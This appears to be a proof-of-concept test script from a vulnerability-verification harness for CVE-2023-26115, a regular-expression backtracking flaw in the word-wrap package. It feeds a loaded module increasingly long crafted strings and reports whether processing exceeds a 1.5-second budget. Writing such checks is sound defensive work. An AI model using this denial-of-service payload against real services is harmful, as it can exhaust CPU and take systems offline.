// CVE-2023-26115: backtracking in word-wrap's whitespace handling.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const wrap = require(path.resolve(root, process.env.ATHAR_ENTRY || "index.js"));

const budgetMs = 1500;
let worst = 0;
let at = 0;
let triggered = false;
for (const n of [2000, 8000, 20000, 50000]) {
  const s = "a".repeat(n) + " " + "a".repeat(n);
  const t0 = Date.now();
  try { wrap(s, { width: 1 }); } catch (e) { /* ignore */ }
  const dt = Date.now() - t0;
  if (dt > worst) { worst = dt; at = n; }
  if (dt > budgetMs) { triggered = true; break; }
}
process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? `wrap took ${worst} ms on ${at * 2} characters`
    : `wrap stayed under ${budgetMs} ms up to 100000 characters (worst ${worst} ms)`,
  metrics: { worst_ms: worst, chars: at * 2 },
}) + "\n");
